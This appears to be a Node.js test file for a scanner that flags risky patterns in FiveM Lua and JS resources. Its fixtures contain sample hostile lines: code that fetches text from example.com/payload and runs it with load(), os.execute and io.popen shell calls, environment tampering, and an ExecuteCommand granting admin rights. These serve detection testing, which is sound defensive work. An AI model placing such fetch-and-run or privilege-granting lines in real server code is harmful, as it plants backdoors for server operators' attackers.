import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { run } from '../../src/commands/scan.js';
function fixture(t, files) {
  const dir = mkdtempSync(path.join(os.tmpdir(), 'devkit-scan-'));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  for (const [rel, body] of Object.entries(files)) {
    mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
    writeFileSync(path.join(dir, rel), body);
  }
  return dir;
}
const manifest = (server = 'server.lua') => `fx_version 'cerulean'\ngame 'gta5'\nserver_script '${server}'`;
const ids = (result, id, severity) => result.findings.filter((f) => f.id === id && (!severity || f.severity === severity));
test('load of fetched text is an error; load of the resource own file is a warning', async (t) => {
  const dir = fixture(t, {
    'fxmanifest.lua': manifest(),
    'server.lua': [
      "PerformHttpRequest('https://example.com/payload', function(status, body)",
      '  load(body)()',
      'end)',
      "local own = LoadResourceFile(GetCurrentResourceName(), 'data.lua')",
      'local fn = load(own)',
    ].join('\n'),
  });
  const result = await run({ cwd: dir, args: [] });
  assert.ok(ids(result, 'dynamic-load', 'error').some((f) => f.line === 2));
  assert.ok(ids(result, 'dynamic-load', 'warn').some((f) => f.line === 5));
  assert.equal(result.exitCode, 1);
});
test('obfuscation signs are warnings and do not fail the run', async (t) => {
  const dir = fixture(t, {
    'fxmanifest.lua': manifest(),
    'server.lua': [
      `local a = "${'\\x6c'.repeat(8)}"`,
      `local b = "${'A'.repeat(220)}"`,
      `local c = string.char(${Array.from({ length: 8 }, (_, i) => 108 + i).join(',')})`,
      `local d = "${'~'.repeat(1010)}"`,
    ].join('\n'),
  });
  const result = await run({ cwd: dir, args: [] });
  const found = ids(result, 'obfuscation', 'warn');
  assert.deepEqual(found.map((f) => f.line), [1, 2, 3, 4]);
  assert.equal(result.exitCode, 0);
});
test('host commands, env tampering, server natives and ACE commands are errors', async (t) => {
  const dir = fixture(t, {
    'fxmanifest.lua': manifest(),
    'server.lua': [
      "os.execute('echo hi')",
      "io.popen('id')",
      'debug.setupvalue(f, 1, 2)',
      'getfenv(1)',
      'setfenv(1, {})',
      'Citizen.InvokeNative(0x1234, 1)',
      "ExecuteCommand('add_ace group.admin command allow')",
      "ExecuteCommand('set sv_licenseKey x')",
    ].join('\n'),
  });
  const result = await run({ cwd: dir, args: [] });
  assert.equal(ids(result, 'host-exec', 'error').length, 2);
  assert.equal(ids(result, 'env-tamper', 'error').length, 3);
  assert.equal(ids(result, 'invoke-native', 'error').length, 1);
  assert.equal(ids(result, 'ace-command', 'error').length, 2);
  assert.equal(result.exitCode, 1);
});
test('JS eval, Function, child_process and fs are errors', async (t) => {
  const dir = fixture(t, {
    'fxmanifest.lua': manifest('server.js'),
    'server.js': [
      "eval('1 + 1')",
      "const build = new Function('return 1')",
      "const child = require('child_process')",
      "const fsp = require('node:fs')",
    ].join('\n'),
  });
  const result = await run({ cwd: dir, args: [] });
  assert.equal(ids(result, 'code-eval', 'error').length, 2);
  assert.equal(ids(result, 'host-access', 'error').length, 2);
  assert.equal(result.exitCode, 1);
});
test('PerformHttpRequest reports a literal host as info and a runtime host as warning', async (t) => {
  const dir = fixture(t, {
    'fxmanifest.lua': manifest(),
    'server.lua': [
      "PerformHttpRequest('https://api.example.com/v1/ping', function() end)",
      "local host = GetConvar('demo_host', '')",
      "PerformHttpRequest('https://' .. host .. '/v1', function() end)",
    ].join('\n'),
  });
  const result = await run({ cwd: dir, args: [] });
  assert.ok(ids(result, 'http', 'info').some((f) => /api\.example\.com/.test(f.message)));
  assert.ok(ids(result, 'http', 'warn').some((f) => f.line === 3));
  assert.equal(result.exitCode, 0);
});
test('escrowed, bytecode and binary files are listed as not scanned', async (t) => {
  const dir = fixture(t, {
    'fxmanifest.lua': manifest(),
    'asset.fxap': 'escrowed',
    'bytecode.lua': Buffer.from([0x1b, 0x4c, 0x75, 0x61, 0x51, 0, 0, 0]),
    'archive.bin': Buffer.from([0, 1, 2, 3]),
  });
  const result = await run({ cwd: dir, args: [] });
  assert.equal(result.notScanned, 3);
  assert.ok(result.findings.some((f) => f.severity === 'info' && f.message === 'not scanned (escrowed)'));
  assert.ok(result.findings.some((f) => f.severity === 'info' && /not scanned: .*bytecode/.test(f.message)));
  assert.ok(result.findings.some((f) => f.severity === 'info' && /not scanned: binary/.test(f.message)));
  assert.equal(result.exitCode, 0);
});
